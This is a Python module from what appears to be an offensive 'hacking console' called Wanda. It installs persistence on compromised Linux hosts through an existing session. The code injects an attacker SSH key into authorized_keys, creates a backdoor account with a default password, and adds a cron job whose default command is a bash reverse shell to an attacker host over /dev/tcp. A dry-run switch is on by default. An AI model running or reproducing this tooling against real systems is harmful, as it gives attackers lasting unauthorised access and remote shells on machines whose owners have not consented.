# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/post_persistence.py — NEW FILE. Persistence mechanisms on Linux.
import json
import os
import socket
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "post_persistence",
    "category": "session",
    "description": "Persistence — add user, SSH key, cron, systemd (on session)",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "SESSION_ID": "",
    "METHOD": "ssh_key",      # ssh_key | user | cron | systemd
    "SSH_PUBKEY": "",         # if METHOD=ssh_key — paste your pubkey
    "NEW_USER": "wanda",
    "NEW_PASS": "Wanda123!",
    "CRON_SCHEDULE": "*/5 * * * *",
    "CRON_CMD": "bash -i >& /dev/tcp/LHOST/LPORT 0>&1",
    "LHOST": "",
    "LPORT": "4444",
    "TIMEOUT": "10",
    "DRY_RUN": "yes",
}
REQUIRED = ["SESSION_ID"]


def _find_session(sid):
    base = "workspaces"
    if not os.path.isdir(base):
        return None
    for ws in os.listdir(base):
        p = f"{base}/{ws}/sessions/{sid}.json"
        if os.path.isfile(p):
            with open(p) as f:
                return json.load(f)
    return None


def _run(session, cmd, timeout):
    target = session["target"]
    host, port = target.rsplit(":", 1)
    port = int(port)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(10)
    try:
        s.connect((host, port))
    except Exception as e:
        return None, str(e)
    try:
        s.sendall((cmd + "\n").encode())
        time.sleep(0.3)
        s.settimeout(timeout)
        data = b""
        start = time.time()
        while time.time() - start < timeout:
            try:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
                if len(data) > 50000:
                    break
                if data.endswith(b"$ ") or data.endswith(b"# "):
                    break
            except socket.timeout:
                break
        return data.decode("utf-8", "ignore"), None
    except Exception as e:
        return None, str(e)
    finally:
        try:
            s.close()
        except Exception:
            pass


def _build_command(options):
    method = options.get("METHOD", "ssh_key").lower()
    if method == "ssh_key":
        key = options.get("SSH_PUBKEY", "").strip()
        if not key:
            return None, "SSH_PUBKEY required for ssh_key method"
        cmd = (
            f"mkdir -p ~/.ssh && echo '{key}' >> ~/.ssh/authorized_keys && "
            f"chmod 600 ~/.ssh/authorized_keys && echo 'key added'"
        )
        return cmd, None
    if method == "user":
        user = options.get("NEW_USER", "wanda")
        passwd = options.get("NEW_PASS", "Wanda123!")
        cmd = (
            f"useradd -m -s /bin/bash {user} 2>/dev/null; "
            f"echo '{user}:{passwd}' | chpasswd 2>/dev/null && "
            f"echo 'user added' || echo 'useradd failed - may need root'"
        )
        return cmd, None
    if method == "cron":
        sched = options.get("CRON_SCHEDULE", "*/5 * * * *")
        cron_cmd = options.get("CRON_CMD", "")
        if not cron_cmd:
            return None, "CRON_CMD required for cron method"
        cmd = (
            f"(crontab -l 2>/dev/null; echo '{sched} {cron_cmd}') | crontab - && echo 'cron added'"
        )
        return cmd, None
    if method == "systemd":
        return None, "systemd persistence not implemented — requires root + user service"
    return None, f"unknown method: {method}"


def run(options, findings=None):
    sid = options["SESSION_ID"].strip()
    method = options.get("METHOD", "ssh_key").lower()
    timeout = int(options.get("TIMEOUT", "10"))
    dry_run = options.get("DRY_RUN", "yes").lower() == "yes"

    module("PERSISTENCE")
    info(f"Session: {sid}")
    info(f"Method: {method}")

    session = _find_session(sid)
    if not session:
        err(f"session '{sid}' not found")
        return

    info(f"Target: {session['target']}")

    cmd, err_msg = _build_command(options)
    if err_msg:
        err(err_msg)
        return

    divider()
    info(f"command: {cmd}")

    if dry_run:
        warn("DRY_RUN=yes — not executing")
        info("set DRY_RUN=no to actually run this")
        divider()
        success("persistence setup — dry run")
        return

    info("executing...")
    output, run_err = _run(session, cmd, timeout)
    if run_err:
        err(f"run failed: {run_err}")
        return

    info(f"output: {output[:500] if output else '(empty)'}")
    if output and "added" in output.lower():
        found("PERSISTENCE INSTALLED")
        if findings:
            findings.add_vuln({
                "type": "persistence_installed",
                "url": session["target"],
                "detail": f"{method}: {cmd[:100]}",
            }, severity="CRITICAL")
    divider()
    success("persistence attempt complete")
    info("verify manually: check the mechanism actually persisted")
